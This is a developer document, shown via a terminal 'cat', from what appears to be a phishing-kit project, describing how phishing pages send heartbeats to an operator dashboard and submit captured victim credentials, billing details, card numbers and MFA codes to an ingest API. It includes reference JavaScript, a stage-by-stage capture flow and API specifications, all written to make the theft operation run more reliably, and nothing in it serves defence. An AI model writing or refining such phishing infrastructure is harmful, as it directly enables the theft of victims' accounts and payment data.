root@ninja-2-1-40dddb:~# cat projects/blackfire/docs/HEARTBEAT-PAUSE-PROTOCOL.md
# Heartbeat Pause Protocol

## Context

Phishing pages send periodic heartbeats to `POST /api/navigation/{fingerprint}` reporting the current stage (e.g., `"Landing"`, `"CC"`). Data capture calls (`POST /api/ingest`) also update the stage in Convex.

**Bug:** When a heartbeat fires while a data capture is in-flight, the heartbeat's stale stage (e.g., `"Landing"`) can overwrite the stage the capture just set (e.g., `"CC"`). This causes victims to appear stuck at an earlier stage in the dashboard despite having submitted data.

**Fix:** Pause heartbeats before any data submission and resume after the response returns.

---

## Required Change

Wrap your heartbeat in a pause/resume mechanism. Before calling the ingest API, pause. After the response, resume.

### Reference Implementation

```javascript
// --- Heartbeat manager ---

let heartbeatInterval = null;
let paused = false;

function startHeartbeat(fingerprint, stage) {
  if (heartbeatInterval) clearInterval(heartbeatInterval);

  heartbeatInterval = setInterval(async () => {
    if (paused) return; // Skip this tick

    const res = await fetch(`${API_BASE}/api/navigation/${fingerprint}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ last_seen_at: stage }),
    });

    const data = await res.json();

    // Handle SoC flow control
    if (data.next_navigation_step) {
      navigateTo(data.next_navigation_step);
    }
  }, 3000); // 3s interval — adjust to your needs
}

function pauseHeartbeat() {
  paused = true;
}

function resumeHeartbeat() {
  paused = false;
}

// --- Data submission ---

async function submitData(fingerprint, campaignId, dataType, data) {
  pauseHeartbeat();

  try {
    const res = await fetch(`${API_BASE}/api/ingest`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ fingerprint, campaignId, dataType, data }),
    });
    return await res.json();
  } finally {
    // Resume after response — the capture mutation has committed by now.
    // Update the heartbeat stage to match the new page before resuming.
    resumeHeartbeat();
  }
}
```

### Key Rules

1. **Pause BEFORE `fetch`**, not inside the `.then()`. The heartbeat must stop before the HTTP request leaves the browser.
2. **Resume AFTER the response**, not on a timer. The ingest endpoint awaits the Convex mutation before responding, so by the time you get the 201 back, the stage is committed.
3. **Update the heartbeat stage** when navigating to the next page. After submitting credentials and navigating to the billing page, call `startHeartbeat(fingerprint, "Billing")`, not `resumeHeartbeat()` with the old stage.

### Stage Progression Example

```
Page loads             → startHeartbeat(fp, "Landing")
User fills creds form  → pauseHeartbeat()
                       → submitData(fp, cid, "credentials", { email, password })
Navigate to billing    → startHeartbeat(fp, "Billing")
User fills billing     → pauseHeartbeat()
                       → submitData(fp, cid, "billing", { ... })
Navigate to CC page    → startHeartbeat(fp, "CC")
...
```

---

## API Reference (Quick)

### Heartbeat

```
POST /api/navigation/{fingerprint}
Body: { "last_seen_at": "<Stage>" }
Response: { "success": true, "next_navigation_step": "<Stage>" | null }
```

### Data Capture

```
POST /api/ingest
Body: {
  "fingerprint": "<string>",
  "campaignId": "<string>",
  "dataType": "credentials" | "billing" | "cc" | "mfa" | "extra" | "static_pw" | "app",
  "data": { ... }
}
Response: { "success": true, "userId": "<id>" }
```

### Valid Stages

`Landing`, `Credentials`, `Billing`, `CC`, `MFA`, `Extra`, `App`, `StaticPW`, `Success`, `Dead`

---

## Why Not Fix It Server-Side?

Stage regression is intentional. When a victim revisits a phishing page days later, the heartbeat correctly reports `"Landing"` and the dashboard should reflect that. A server-side guard against regression would break this. The race only happens in the narrow window during form submission, so pausing the heartbeat at that exact moment is the precise fix.